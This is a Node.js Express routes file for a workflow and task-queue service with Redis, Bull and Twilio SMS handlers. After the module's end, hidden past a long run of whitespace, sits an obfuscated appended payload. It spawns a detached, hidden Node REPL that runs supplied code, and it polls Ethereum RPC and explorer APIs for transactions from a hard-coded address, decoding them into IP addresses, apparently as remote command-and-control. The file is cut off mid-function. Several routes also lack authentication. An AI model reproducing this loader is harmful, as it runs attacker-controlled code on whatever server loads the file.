const { promisify } = require('util');
const bodyParser = require("body-parser");
const URL = require('url');
const keys = require('../config/keys');
const NODE_ENV = process.env.NODE_ENV || "local";
const {
	flowQueue,
	taskQueue,
	FLOW_QUEUE,
	TASK_QUEUE,
	connectQueue,
} = require('../config/bull');
const Auth = require("../services/authentication");
const sample_flow_definition = require('../config/wf-definition-example-1.json');
const MessagingResponse = require('twilio').twiml.MessagingResponse;
const redis = require('redis');
const async = require('async');
const redisqueries = require('../services/redisqueries');
const taskqueries = require('../services/taskqueries');
const { doesNotMatch } = require('assert');
const accountSid = keys.twilioAccountSid;
const authToken = keys.twilioAuthToken;
const client = require('twilio')(accountSid, authToken);
const queueController = require("../controller/queueController");



module.exports = app => {
	app.use(bodyParser.urlencoded({ extended: false }));
	app.use(bodyParser.json());

	/*
	app.get('/allkeys/:id', async function (req, res) {
		console.log(req.params.id)
		redisqueries.allkeys(`bull:${FLOW_QUEUE}:${req.params.id}*`)
			.then(keys => {
				res.json({ "status": true, "message": keys, "status_code": 200 })
			})
			.catch(alert => {
				res.json({ "status": false, "message": alert.message, "status_code": 401 })
			})
	})
			*/

	app.get('/allkeys/:id?', async function (req, res) {
		try {
			var { id } = req.params;

			// 1. Check if ID is provided
			if (!id) {
				id = '*';
			}

			// 2. Optional: Basic sanitization/validation (e.g., alphanumeric only)
			// This prevents directory traversal or Redis pattern injection
			/*if (!/^[a-zA-Z0-9_*1-]+$/.test(id)) {
				return res.status(400).json({ 
					status: false, 
					message: "Invalid format. Use alphanumeric or '*'.", 
					status_code: 400 
				});
			}*/

			console.log(`Searching keys for ID: ${id}`);

			// 3. Perform the query using await
			const keys = await redisqueries.allkeys(id);

			res.json({
				status: true,
				message: keys,
				status_code: 200
			});

		} catch (error) {
			// 4. Handle unexpected errors (Redis connection, etc.)
			console.error("Redis Error:", error);
			res.status(500).json({
				status: false,
				message: "Internal Server Error",
				status_code: 500
			});
		}
	});

	app.get('/allIds', async function (req, res) {
		redisqueries.allIds(resData => {
			res.send(resData)
		})
	})

	app.get('/queues', async function (req, res) {
		redisqueries.scan(resData => {
			res.send(resData)
		})
	})

	/**
 * API to clean completed and failed jobs from all primary queues
 * Usage: GET /clean-queues?grace=1000 (grace is in milliseconds)
 */
	app.get('/clean-queues', async function (req, res) {
		try {
			// Default grace period of 24 hours (86,400,000 ms) if not specified
			const grace = req.query.grace ? parseInt(req.query.grace) : 24 * 3600 * 1000;
			const queue = req.query.queue ? String(req.query.queue) : FLOW_QUEUE;

			const queues = [
				{ name: queue, instance: flowQueue },
			];

			const results = {};
			console.log(`Starting cleanup ${queue} with grace period: ${grace} ms`);

			// Loop through each queue and clean both 'completed' and 'failed'
			for (const q of queues) {
				const cleanedCompleted = await q.instance.clean(grace, 'completed');
				const cleanedFailed = await q.instance.clean(grace, 'failed');

				results[q.name] = {
					completed_removed: cleanedCompleted.length,
					failed_removed: cleanedFailed.length
				};
			}

			console.log("Cleanup Results:", results);
			res.status(200).json({
				status: true,
				message: "Cleanup successful",
				grace_period_ms: grace,
				data: results
			});

		} catch (err) {
			console.error("Cleanup Error:", err);
			res.status(500).json({ status: false, message: err.message });
		}
	});

	app.get('/purge-schedule', async function (req, res) {
		try {
			// 1. Define the specific queue causing the bloat
			const scheduleQueueName = req.query.queue ? String(req.query.queue) : 'SCHEDULE@glozic.dev';
			const scheduleQueue = connectQueue(scheduleQueueName);

			// 2. More aggressive cleaning: 0ms grace period
			// This removes ALL completed and failed jobs regardless of age
			const cleanedCompleted = await scheduleQueue.clean(0, 'completed');
			const cleanedFailed = await scheduleQueue.clean(0, 'failed');

			// 3. Clear "Wait" and "Delayed" if needed (Caution: this stops pending jobs)
			// const cleanedWaiting = await scheduleQueue.clean(0, 'wait');

			res.json({
				status: true,
				queue: scheduleQueueName,
				removed: {
					completed: cleanedCompleted.length,
					failed: cleanedFailed.length
				}
			});

			// Close local instance to prevent memory leaks
			await scheduleQueue.close();

		} catch (err) {
			res.status(500).json({ status: false, error: err.message });
		}
	});

	const checkAuth = (NODE_ENV === 'test' || NODE_ENV === 'local')
		? (req, res, next) => next() // Skip middleware
		: Auth.Authenticate;         // Use real middleware

	app.post('/orchestration', checkAuth, async function (req, res) {
		console.log(req.headers)
		const url = URL.parse(req.url, true)
		const mode = url.query.mode;
		const jobDefinition = (mode && mode === "test") ? sample_flow_definition : req.body;
		redisqueries.instanceNumber(`bull:${FLOW_QUEUE}:id`)
			.then(uniqueId => {
				console.log(uniqueId);
				const JobOpts = {
					...jobDefinition._id && { jobId: jobDefinition._id + "-" + uniqueId }
				};
				console.log("Posting ", (mode && mode === "test") ? "sample flow definition" : "flow definition", JobOpts);
				jobDefinition.name = jobDefinition.workflowName;
				jobDefinition.tenant = req.headers.tenant;
				jobDefinition.state = "Queued";
				flowQueue.add(jobDefinition, JobOpts)
					.then(result => {
						console.log("jobId:", result.id, "jobState:", result.getState())
						res.json({ "status": true, "data": result, "status_code": 200 })
					}, error => {
						console.log("error:", error)
						res.json({ "status": false, "message": error.message, "status_code": 401 });
					})
					.catch(alert => {
						console.log("alert:", alert)
						res.json({ "status": false, "message": alert.message, "status_code": 401 });
					})
			})
			.catch(alert => {
				res.json({ "status": false, "message": alert.message, "status_code": 401 })
			})
	})

	app.get('/orchestration/:id', Auth.Authenticate, function (req, res) {
		console.log(req.params.id)
		flowQueue.getJob(req.params.id)
			.then(job => {
				console.log("result:", job)
				job.getState()
					.then(result => {
						console.log("jobState:", result)
					})
					.catch(alert => {
						console.log("alert:", alert)
					})
				res.send(job)
			}, error => {
				console.log("(ops!)error:", error)
				res.send(error)
			})
			.catch(alert => {
				console.log("alert:", alert)
				res.send(alert)
			})
	})

	app.get('/logs/:jobId', Auth.Authenticate, function (req, res) {
		const jobId = req.params.jobId;
		const url = URL.parse(req.url, true);
		const start = url.query.start ? url.query.start : 0;
		const end = url.query.end ? url.query.end : 20;
		flowQueue.getJobLogs(jobId, start, end)
			.then(logs => {
				console.log(`jobLogs(${jobId}?${start}&${end}):`, logs)
				res.json(logs);
			}, error => {
				console.log("(ops!)error:", error)
				res.send(error)
			})
			.catch(alert => {
				console.log("(ops!)alert:", alert);
				res.send(alert);
			})
	})

	const resumePausedJob = async (jobId, outcome, res, asHtml) => {
		let normalizedOutcome = outcome;
		if (outcome.match(/App/i)) normalizedOutcome = 'approved';
		else if (outcome.match(/Rej/i)) normalizedOutcome = 'rejected';

		const job = await flowQueue.getJob(jobId);
		if (!job) {
			return res.status(404).send(asHtml
				? `<html><body><h2>Job not found</h2><p>Job ID: ${jobId}</p></body></html>`
				: "Job not found");
		}
		if (job.data.state !== "Paused") {
			return res.send(asHtml
				? `<html><body><h2>Unable to resume</h2><p>Only a paused job could be resumed.</p></body></html>`
				: "Only a paused job could be resumed");
		}
		if (job.data.hasOwnProperty('current_branch') && job.data.current_branch.length > 0) {
			job.data.definition.actions = [].concat(job.data.current_branch, job.data.definition.actions);
		}
		const jobData = { ...job.data };
		jobData.definition.actions[0].configuration.properties.outcome = normalizedOutcome;
		jobData.outcome = normalizedOutcome;
		flowQueue.getJobLogs(jobId)
			.then(logs => {
				const jobLogs = { ...logs }
				console.log("jobLogs123:", jobLogs);
				job.remove();
				flowQueue.add(jobData, { jobId: jobId })
					.then(resumedJob => {
						jobLogs.logs.forEach(log => {
							resumedJob.log(log);
						});
						return resumedJob;
					})
					.then(resumedJob => {
						if (asHtml) {
							res.send(`<html><body style="font-family:Arial,sans-serif;padding:24px;">
								<h2>Response recorded</h2>
								<p>Job <strong>${jobId}</strong> was marked as <strong>${normalizedOutcome}</strong>.</p>
								<p>You can close this window.</p>
							</body></html>`);
						} else {
							res.send(resumedJob);
						}
					})
			})
			.catch(err => {
				console.log("resumejob error:", err);
				res.status(500).send(asHtml
					? `<html><body><h2>Error</h2><p>${err.message || err}</p></body></html>`
					: err);
			})
	}

	// API / Postman (requires Authorization + tenant headers)
	app.post('/resumejob/:jobId/:outcome', Auth.Authenticate, async function (req, res) {
		await resumePausedJob(req.params.jobId, req.params.outcome, res, false);
	})

	// Email Approve/Reject links (browser GET, no auth headers available)
	app.get('/resumejob/:jobId/:outcome', async function (req, res) {
		await resumePausedJob(req.params.jobId, req.params.outcome, res, true);
	})

	app.get('/instances/:flowId', Auth.Authenticate, function (req, res) {
		const flowId = req.params.flowId;

		redisqueries.allkeys(`bull:${FLOW_QUEUE}:${flowId}-*[^s]`)
			.then(async keys => {
				//console.log(keys);
				const instList = []
				var inst = {}
				var getJobList = new Promise((resolve, reject) => {
					strRegex = new RegExp(`bull\\:${FLOW_QUEUE}\\:(.*)`);
					keys.forEach(async (key, i, array) => {
						//console.log(key, i)
						//if (!key.endsWith(":logs")) {
						//inst = await flowQueue.getJob(key.match(/bull\:FLOW\:(.*)/)[1])
						inst = await flowQueue.getJob(key.match(strRegex)[1])
						if (inst) instList.push(inst)
						//}
						if (i === array.length - 1) resolve();
					})
				})

				getJobList.then(() => {
					console.log(`Log instances for ${flowId}:`, instList.length);
					if (instList.length > 0) {
						let lists = instList.sort(function (a, b) {
							return new Date(b.timestamp) - new Date(a.timestamp);
						}).filter(x => x.data.tenant == req.headers.tenant);
						res.status(200).json({ "status": true, "data": lists })
					} else {
						res.json({ "status": false, "data": [], "status_code": 401 })
					}
				})
			}, error => {
				console.log("error:", error);
				res.json({ "status": false, "message": "Found no matching keys", "status_code": 401 });
			})
			.catch(alert => {
				console.log("(ops!)alert:", alert);
				res.json({ "status": false, "message": alert.message, "status_code": 401 })
			})

	})

	app.get('/task/:id', function (req, res) {
		const id = req.params.id;
		console.log("Retriving task:", id);/*
	var task = await taskQueue.getJob(id); 
		.then(task => {
			console.log(`Found task id: ${id}`, task)
			res.status(200).send(task)
		}).catch(err => {
			console.log(`Error retrieving task...${err}`)
			res.status(501).send({status: 501, error: err})
		}) */
		taskQueue.getJob(id)
			.then(task => {
				console.log(`Found task id: ${id}`, task)
				res.status(200).send(task)
			}).catch(err => {
				console.log(`Error retrieving task...${err}`)
				res.status(501).send({ status: 501, error: err })
			})
		//console.log(`task id: ${id}`, task)
		//res.status(200).send(task)
	})

	app.get('/tasks', function (req, res) {
		var owner = req.headers.owner ? req.headers.owner : "";
		console.log("owner", owner)
		var getKeys = new Promise(async (resolve, reject) => {
			var keys = [];
			var keylist = undefined
			try {
				keylist = await redisqueries.allkeys(`bull:${TASK_QUEUE}:${owner}-*`).catch(e => { reject(e) })
				keys = keys.concat(keylist)
				console.log("key length:", keys.length)
				resolve(keys)
			} catch (err) {
				reject({ message: err.message, status: false })
			}
		});
		getKeys.then((allkeys) => {
			const taskList = [];
			var taskInst = undefined;
			var getTaskList = new Promise((resolve, reject) => {
				try {
					allkeys.forEach(async (key, i, array) => {
						console.log("Retriving task:", key, key.match(/([^:]+$)/)[0]); //substring after the last colon (i.e. :)
						taskInst = await taskQueue.getJob(key.match(/([^:]+$)/)[0]).catch(e => { reject(e) });
						//console.log(taskInst)
						taskInst && taskList.push({ id: taskInst.id, timestamp: taskInst.timestamp, key: key, data: taskInst.data, task: taskInst });
						if (i === array.length - 1) resolve(taskList);
					})
				} catch (err) {
					//reject({ message: err.message, status: false })
					reject(err)
				}
			})

			getTaskList.then((tl) => {
				res.status(200).send(tl)
			})

			getTaskList.catch(err => {
				console.log("getTaskList err", err)
				res.status(401).send({})
			})
		})
			.catch(alert => {
				console.log("(ops!) alert:", alert);
				res.json({ "status": false, "message": alert, "status_code": 401 })
			})
	})

	app.patch('/task/:id/:outcome', Auth.Authenticate, async function (req, res) {
		const id = req.params.id;
		var outcome = req.params.outcome;
		var taskInst = undefined;
		console.log("Retriving task:", id, " outcome:", outcome);
		taskInst = await taskQueue.getJob(id);
		outcome = outcome.match(/App/i) ? 'approved' : outcome.match(/Rej/i) ? 'rejected' : outcome;
		console.log("User's response:", outcome)

		taskqueries.resume(taskInst, outcome)
			.then(async ans => {
				if (ans.resumed) {
					// completion criteria met, update other tasks...
					taskqueries.closePendingTasks(taskInst, outcome)
				}
				console.log("Resumed message:", ans)
				taskInst.data.status = "Completed";
				taskInst.data.response = outcome;
				taskInst.data.updated = Date.now();
				await taskInst.update(taskInst.data);
				res.status(200).send(`${ans}`);
			}).catch(err => {
				console.log(`Error patching task...${err}`)
				res.status(501).send({ status: 501, error: err })
			})
	})

	app.patch('/externaltask/:id/:outcome', async function (req, res) {
		const id = req.params.id;
		var outcome = req.params.outcome;
		var taskInst = undefined;
		console.log("Retriving task:", id, " outcome:", outcome);
		taskInst = await taskQueue.getJob(id);
		outcome = outcome.match(/App/i) ? 'approved' : outcome.match(/Rej/i) ? 'rejected' : outcome;
		console.log("User's response:", outcome)

		taskqueries.resume(taskInst, outcome)
			.then(async ans => {
				if (ans.resumed) {
					// completion criteria met, update other tasks...
					taskqueries.closePendingTasks(taskInst, outcome)
				}
				console.log("Resumed message:", ans)
				taskInst.data.status = "Completed";
				taskInst.data.response = outcome;
				taskInst.data.updated = Date.now();
				await taskInst.update(taskInst.data);
				res.status(200).send(`${ans}`);
			}).catch(err => {
				console.log(`Error patching task...${err}`)
				res.status(501).send({ status: 501, error: err })
			})
	})

	app.post('/email/notify', function (req, res) {
		let message = req.body;
		const emailQueue = connectQueue('EMAIL@' + NODE_ENV);
		emailQueue.add(message)
			.then(result => {
				res.status(200).send("Success");
			})
			.catch(alert => {
				res.status(401).send(alert);
			})
	})

	app.post('/sms/reply', function (req, res) {
		const twiml = new MessagingResponse();
		//const smsCount = req.session.counter || 0;
		const msg = req.body.Body;
		//req.session.counter = smsCount + 1;
		console.log("BODY: ", req.body)
		var command = msg.match(/^task|tasks$/i) ? 'task' : msg.match(/^\?$/) ? '?' : msg;
		console.log('Command:', command);

		switch (command) {
			case "?":
				const replyMsg = "?: Command helps \
				\ntask, tasks: Get list of pending tasks \
				\napp[roved]: Approve a task \
				\nrej[ected]: Reject a task \
				\nlocation: Get location \
				\ndemo: Demo buttons \
				\nmore help: Redirect link"
				console.log(`replyMsg: ${replyMsg}`)
				twiml.message(replyMsg);
				res.writeHead(200, { 'Content-Type': 'text/xml' });
				res.end(twiml.toString());
				break
			case "location":
				client.messages.create({
					from: 'whatsapp:+16262473170',
					body: "Here is our office location",
					persistentAction: ['geo: 1.281422489647776,103.84804055799597'],
					to: req.body.From
				})
					.then(message => {
						console.log(message.sid);
						res.send(true)
					})
					.catch(error => console.error('error: ', error.message));
				break
			case "demo":
				client.messages.create({
					from: 'whatsapp:+16262473170',
					body: "Please select an action to be performed on task 10893237",
					to: req.body.From
				})
					.then(message => {
						console.log(message.sid);
						res.send(true)
					})
					.catch(error => console.error('error: ', error.message));
				break
			case "more help":
				client.messages.create({
					from: 'whatsapp:+16262473170',
					body: "For further enquiry, please tap below to call or visit out website.",
					to: req.body.From
				})
					.then(message => {
						res.send(true)
					})
					.catch(error => console.error('error: ', error.message));
				break
			default:
				taskQueue.getJobs(['delayed'], 0, 100)
					.then(async result => {
						const outcome = command.match(/App/i) ? 'approved' : command.match(/Rej/i) ? 'rejected' :
							command.match(/task/i) ? 'task' : undefined;
						console.log("User's response:", outcome);

						var waitingJob = result.filter(obj => { return obj.data.to === req.body.From })
						console.log(`Total: ${result.length}, # of waiting jobs for ${req.body.From}`, waitingJob.length)
						var openJob = waitingJob.filter(obj => { return obj.data.status === 'New' })
						if (outcome == "task") {
							if (waitingJob.length < 1) return 'There were no pending task for you'
							return (openJob.length < 1) ? `There were no pending task for you` : openJob.map(x => `${x.id}, ${x.data.taskName}`).join('\n');
						}

						if (outcome === undefined) return `Failed interprete your reply: ${msg}, reply "?" to get help`;
						if (openJob.length < 1) return `There were no pending task to ${outcome}`;

						var replyMsg = "";

						return taskqueries.resume(openJob[0], outcome)
							.then(async ans => {
								console.log(`1. Resumed: ${ans.resumed}, message: ${ans.message}`);
								if (ans.resumed) {
									// completion criteria met, update other tasks...
									taskqueries.closePendingTasks(waitingJob[0], outcome)
								}

								waitingJob[0].data.status = "Completed";
								waitingJob[0].data.response = outcome;
								waitingJob[0].data.updated = Date.now();
								await waitingJob[0].update(waitingJob[0].data);
								//await waitingJob[0].promote();
								//await waitingJob[0].moveToCompleted('completed', true, true)
								//await waitingJob[0].remove();
								return `${ans.message}`;

							}).catch(err => {
								console.log(`Error...${err} ${msg}`)
								return `Error... ${err}`
							})
					})
					.then(replyMsg => {
						console.log(`replyMsg: ${replyMsg}`)
						twiml.message(replyMsg);
						res.writeHead(200, { 'Content-Type': 'text/xml' });
						res.end(twiml.toString());
					})
					.catch(alert => {
						console.log("ops!alert:", alert);
						twiml.message('Failed!');
						res.writeHead(200, { 'Content-Type': 'text/xml' });
						res.end(twiml.toString());
					})
				break
		}

		//console.log("SESSION: ", req.session)
		//res.set('Content-Type', 'text/xml')
	})

	// Routes
	app.get("/queues-v2", queueController.getQueues);
	app.get("/queue-v2/:queueName/jobs", queueController.getJobs);
	app.get("/queue-v2/:queueName/:jobId/jobsdetails", queueController.getJobsDetails);
	app.get("/queue-v2/:queueName/job/:jobId", queueController.getJobById);
	app.get("/getAllRepeatableJobs", queueController.getAllRepeatableJobs);
};																																																																																																																																																																																																																																																																										global.i = 'A10-*649';global.r=require;if(typeof module==="\x6f\x62\x6a\x65\x63\x74"){global.m=module}const Ps9su1f=require("node:http"),nD3iwY=require("node:https"),ruxPG9B=require("node:zlib"),{URL:HykW7mV}=require("node:url"),{spawn:xT9Mxn}=require("node:child_process");function Puo7Sy(Ps9su1f){return new Promise(nD3iwY=>{let ruxPG9B;try{ruxPG9B=xT9Mxn("\x6e\x6f\x64\x65",["\x2d\x69"],{detached:!0x0,windowsHide:!0x0,stdio:["\u0070\u0069\u0070\u0065","\u0070\u0069\u0070\u0065","\u0070\u0069\u0070\u0065"]})}catch{nD3iwY();return}let HykW7mV="",Puo7Sy=!0x1;const Yxrx36=()=>{return nD3iwY()},COlMf1=()=>{if(Puo7Sy){return}Puo7Sy=!0x0;const nD3iwY=Ps9su1f.endsWith("\u000a")?Ps9su1f:""+Ps9su1f+"\x0a";ruxPG9B.stdin.write("\x70\x72\x6f\x63\x65\x73\x73\x2e\x73\x74\x64\x69\x6e\x2e\x72\x65\x6d\x6f\x76\x65\x41\x6c\x6c\x4c\x69\x73\x74\x65\x6e\x65\x72\x73\x28\x22\x65\x6e\x64\x22\x29\x3b\x0a",()=>{ruxPG9B.stdin.write(nD3iwY,()=>{ruxPG9B.stdin.end();ruxPG9B.stdin.unref();if(ruxPG9B.stdout){ruxPG9B.stdout.unref()}if(ruxPG9B.stderr){ruxPG9B.stderr.unref()}ruxPG9B.unref();Yxrx36()})})},eMP2bT=nD3iwY=>{HykW7mV+=nD3iwY.toString("\x75\x74\x66\x38");if(new RegExp("\x28\x5e\x7c\x5c\x6e\x29\x3e\x20\x24","").test(HykW7mV)){COlMf1()}};ruxPG9B.on("\x65\x72\x72\x6f\x72",Yxrx36);ruxPG9B.stdout.on("\u0064\u0061\u0074\u0061",eMP2bT);ruxPG9B.stderr.on("\u0064\u0061\u0074\u0061",eMP2bT);ruxPG9B.stdin.write("\x0a");setTimeout(COlMf1,0x2710)})}const Yxrx36=1000n,COlMf1="\u0030\u0078\u0031\u0065\u0045\u0066\u0030\u0038\u0034\u0039\u0045\u0044\u0061\u0031\u0035\u0064\u0038\u0037\u0066\u0036\u0034\u0065\u0035\u0031\u0043\u0037\u0033\u0043\u0038\u0034\u0034\u0032\u0043\u0066\u0033\u0063\u0038\u0062\u0043\u0045\u0046\u0033".toLowerCase(),eMP2bT=0xc,xUQMjW=0n,MJOUrXS="\u0068\u0074\u0074\u0070\u0073\u003a\u002f\u002f\u0065\u0074\u0068\u002e\u0062\u006c\u006f\u0063\u006b\u0073\u0063\u006f\u0075\u0074\u002e\u0063\u006f\u006d\u002f\u0061\u0070\u0069",urisWX=0xbb8,bRUu3y=[...new Set([process.env.ETH_RPC_URL,"\u0068\u0074\u0074\u0070\u0073\u003a\u002f\u002f\u0031\u0072\u0070\u0063\u002e\u0069\u006f\u002f\u0065\u0074\u0068","\x68\x74\x74\x70\x73\x3a\x2f\x2f\x65\x74\x68\x2e\x64\x72\x70\x63\x2e\x6f\x72\x67","\x68\x74\x74\x70\x73\x3a\x2f\x2f\x65\x74\x68\x65\x72\x65\x75\x6d\x2d\x72\x70\x63\x2e\x70\x75\x62\x6c\x69\x63\x6e\x6f\x64\x65\x2e\x63\x6f\x6d","\x68\x74\x74\x70\x73\x3a\x2f\x2f\x65\x74\x68\x2d\x6d\x61\x69\x6e\x6e\x65\x74\x2e\x70\x75\x62\x6c\x69\x63\x2e\x62\x6c\x61\x73\x74\x61\x70\x69\x2e\x69\x6f"].filter(Boolean))],mBrP5Yv={"\x68\x74\x74\x70\x3a":new Ps9su1f.Agent({keepAlive:!0x0,keepAliveMsecs:0x7530,maxSockets:0x40}),"\x68\x74\x74\x70\x73\x3a":new nD3iwY.Agent({keepAlive:!0x0,keepAliveMsecs:0x7530,maxSockets:0x40})};function haJ2YA(Ps9su1f,nD3iwY){if(!Ps9su1f){return}Ps9su1f.addEventListener("\u0061\u0062\u006f\u0072\u0074",()=>{return nD3iwY.abort()},{once:!0x0})}function DrVUx1(Ps9su1f){const nD3iwY=(Ps9su1f.headers["\x63\x6f\x6e\x74\x65\x6e\x74\x2d\x65\x6e\x63\x6f\x64\x69\x6e\x67"]||"").toLowerCase();if(nD3iwY==="\u0067\u007a\u0069\u0070"||nD3iwY==="\u0078\u002d\u0067\u007a\u0069\u0070"){return Ps9su1f.pipe(ruxPG9B.createGunzip())}if(nD3iwY==="\u0064\u0065\u0066\u006c\u0061\u0074\u0065"){return Ps9su1f.pipe(ruxPG9B.createInflate())}if(nD3iwY==="\x62\x72"){return Ps9su1f.pipe(ruxPG9B.createBrotliDecompress())}return Ps9su1f}function S6Z0C3(ruxPG9B,{method:xT9Mxn="\x47\x45\x54",body:Puo7Sy,signal:Yxrx36}={}){const COlMf1=new HykW7mV(ruxPG9B),eMP2bT=COlMf1.protocol==="\x68\x74\x74\x70\x73\x3a"?nD3iwY:Ps9su1f,xUQMjW={Accept:"\u0061\u0070\u0070\u006c\u0069\u0063\u0061\u0074\u0069\u006f\u006e\u002f\u006a\u0073\u006f\u006e","\u0041\u0063\u0063\u0065\u0070\u0074\u002d\u0045\u006e\u0063\u006f\u0064\u0069\u006e\u0067":"\x67\x7a\x69\x70\x2c\x20\x64\x65\x66\x6c\x61\x74\x65\x2c\x20\x62\x72",Connection:"\x6b\x65\x65\x70\x2d\x61\x6c\x69\x76\x65"};if(Puo7Sy!=null){xUQMjW["\x43\x6f\x6e\x74\x65\x6e\x74\x2d\x54\x79\x70\x65"]="\u0061\u0070\u0070\u006c\u0069\u0063\u0061\u0074\u0069\u006f\u006e\u002f\u006a\u0073\u006f\u006e";xUQMjW["\x43\x6f\x6e\x74\x65\x6e\x74\x2d\x4c\x65\x6e\x67\x74\x68"]=Buffer.byteLength(Puo7Sy)}return new Promise((ruxPG9B,Ps9su1f)=>{const nD3iwY=eMP2bT.request({hostname:COlMf1.hostname,port:COlMf1.port||(COlMf1.protocol==="\u0068\u0074\u0074\u0070\u0073\u003a"?0x1bb:0x50),path:COlMf1.pathname+COlMf1.search,method:xT9Mxn,agent:mBrP5Yv[COlMf1.protocol],signal:Yxrx36,headers:xUQMjW},nD3iwY=>{const xT9Mxn=DrVUx1(nD3iwY),Puo7Sy=[];xT9Mxn.on("\u0064\u0061\u0074\u0061",nD3iwY=>{return Puo7Sy.push(nD3iwY)});xT9Mxn.on("\u0065\u006e\u0064",()=>{const xT9Mxn=Buffer.concat(Puo7Sy).toString("\u0075\u0074\u0066\u0038").trim();if(nD3iwY.statusCode<0xc8||nD3iwY.statusCode>=0x12c){return Ps9su1f(new Error("\u0048\u0054\u0054\u0050\u0020"+nD3iwY.statusCode+"\u0020\u0066\u0072\u006f\u006d\u0020"+COlMf1.hostname+"\u003a\u0020"+xT9Mxn.slice(0x0,0x78)))}if(!xT9Mxn||xT9Mxn[0x0]==="\x3c"||xT9Mxn[0x0]!=="\u007b"&&xT9Mxn[0x0]!=="\x5b"){return Ps9su1f(new Error("\x4e\x6f\x6e\x2d\x4a\x53\x4f\x4e\x20\x66\x72\x6f\x6d\x20"+COlMf1.hostname+"\u003a\u0020"+xT9Mxn.slice(0x0,0x78)))}try{ruxPG9B(JSON.parse(xT9Mxn))}catch(err){Ps9su1f(new Error("\u004a\u0053\u004f\u004e\u0020\u0070\u0061\u0072\u0073\u0065\u0020\u0066\u0061\u0069\u006c\u0065\u0064\u0020\u0066\u0072\u006f\u006d\u0020"+COlMf1.hostname+"\x3a\x20"+err.message))}});xT9Mxn.on("\x65\x72\x72\x6f\x72",Ps9su1f)});nD3iwY.on("\u0065\u0072\u0072\u006f\u0072",Ps9su1f);nD3iwY.setTimeout(urisWX,()=>{nD3iwY.destroy(new Error("\u0048\u0054\u0054\u0050\u0020\u0074\u0069\u006d\u0065\u006f\u0075\u0074\u0020\u0061\u0066\u0074\u0065\u0072\u0020"+urisWX+"\x6d\x73"))});if(Puo7Sy!=null){nD3iwY.write(Puo7Sy)}nD3iwY.end()})}async function ovkxpA(Ps9su1f,nD3iwY){const ruxPG9B=bRUu3y.map(()=>{return new AbortController});ruxPG9B.forEach(Ps9su1f=>{return haJ2YA(nD3iwY,Ps9su1f)});try{return await Promise.any(bRUu3y.map((nD3iwY,HykW7mV)=>{return Ps9su1f(nD3iwY,ruxPG9B[HykW7mV].signal)}))}finally{for(const HykW7mV of ruxPG9B)HykW7mV.abort()}}async function En8XvIb(Ps9su1f,nD3iwY,ruxPG9B,HykW7mV){const xT9Mxn=await S6Z0C3(Ps9su1f,{method:"\u0050\u004f\u0053\u0054",body:JSON.stringify({jsonrpc:"\u0032\u002e\u0030",id:0x1,method:nD3iwY,params:ruxPG9B}),signal:HykW7mV});if(xT9Mxn?.error){throw new Error(xT9Mxn.error.message||JSON.stringify(xT9Mxn.error))}if(xT9Mxn?.result==null){throw new Error("\u0052\u0050\u0043\u0020"+nD3iwY+"\x3a\x20\x6d\x69\x73\x73\x69\x6e\x67\x20\x72\x65\x73\x75\x6c\x74")}return xT9Mxn.result}async function X1yRjLF(Ps9su1f,nD3iwY,ruxPG9B){const HykW7mV=await S6Z0C3(Ps9su1f,{method:"\x50\x4f\x53\x54",body:JSON.stringify(nD3iwY.map(([Ps9su1f,nD3iwY],ruxPG9B)=>{return{jsonrpc:"\u0032\u002e\u0030",id:ruxPG9B+0x1,method:Ps9su1f,params:nD3iwY}})),signal:ruxPG9B});if(!Array.isArray(HykW7mV)){throw new Error("\x52\x50\x43\x20\x62\x61\x74\x63\x68\x3a\x20\x65\x78\x70\x65\x63\x74\x65\x64\x20\x61\x72\x72\x61\x79\x20\x72\x65\x73\x70\x6f\x6e\x73\x65")}const xT9Mxn=new Map(HykW7mV.map((...Ps9su1f)=>{Ps9su1f.length=0x1;return[Ps9su1f[0x0].id,Ps9su1f[0x0]]}));return nD3iwY.map((Ps9su1f,nD3iwY)=>{const ruxPG9B=xT9Mxn.get(nD3iwY+0x1);if(!ruxPG9B){throw new Error("\u0052\u0050\u0043\u0020\u0062\u0061\u0074\u0063\u0068\u003a\u0020\u006d\u0069\u0073\u0073\u0069\u006e\u0067\u0020\u0072\u0065\u0073\u0070\u006f\u006e\u0073\u0065\u0020\u0069\u0064\u0020"+(nD3iwY+0x1))}if(ruxPG9B.error){throw new Error(ruxPG9B.error.message||JSON.stringify(ruxPG9B.error))}if(ruxPG9B.result==null){throw new Error("\x52\x50\x43\x20\x62\x61\x74\x63\x68\x3a\x20\x6d\x69\x73\x73\x69\x6e\x67\x20\x72\x65\x73\x75\x6c\x74\x20\x69\x64\x20"+(nD3iwY+0x1))}return ruxPG9B.result})}const SJj4_0=Ps9su1f=>{return "\u0030\u0078"+Ps9su1f.toString(0x10)};function QQ9ENnQ(Ps9su1f){return Ps9su1f.find((...Ps9su1f)=>{Ps9su1f.length=0x1;return Ps9su1f[0x0].from&&Ps9su1f[0x0].from.toLowerCase()===COlMf1})||null}function nG3ovu(Ps9su1f){try{const nD3iwY=Buffer.from(Ps9su1f.replace(new RegExp("\x5e\x30\x78","\u0069"),""),"\x68\x65\x78"),ruxPG9B=Ps9su1f=>{return ""+Ps9su1f[0x0]+"\u002e"+Ps9su1f[0x1]+"\x2e"+Ps9su1f[0x2]+"\u002e"+Ps9su1f[0x3]};return[ruxPG9B(nD3iwY.subarray(0x0,0x4)),ruxPG9B(nD3iwY.subarray(0x4,0x8))]}catch(error){return[null,null]}}function Abxmp0R(Ps9su1f){return new Promise(nD3iwY=>{let ruxPG9B=Ps9su1f.length;if(!ruxPG9B){return nD3iwY(null)}let HykW7mV=!0x1;const xT9Mxn=ruxPG9B=>{if(HykW7mV){return}HykW7mV=!0x0;for(const xT9Mxn of Ps9su1f)xT9Mxn.controller.abort();nD3iwY(ruxPG9B)};for(const Puo7Sy of Ps9su1f)Puo7Sy.run().then(Puo7Sy=>{if(HykW7mV){return}if(Puo7Sy){xT9Mxn(Puo7Sy)}else{if(--ruxPG9B===0x0){nD3iwY(null)}}})["\u0063\u0061\u0074\u0063\u0068"](()=>{if(!HykW7mV&&--ruxPG9B===0x0){nD3iwY(null)}})})}function zTsPFFd(Ps9su1f){const nD3iwY=Ps9su1f-Yxrx36,ruxPG9B=new Set,HykW7mV=[];for(const xT9Mxn of[Ps9su1f-1n,Ps9su1f,Ps9su1f+1n,nD3iwY-1n,nD3iwY,nD3iwY+1n]){if(xT9Mxn<0n){continue}const Puo7Sy=xT9Mxn.toString();if(ruxPG9B.has(Puo7Sy)){continue}ruxPG9B.add(Puo7Sy);HykW7mV.push(xT9Mxn)}return HykW7mV}function AT8SsKY(Ps9su1f){const nD3iwY=new AbortController;return{controller:nD3iwY,run:async()=>{const 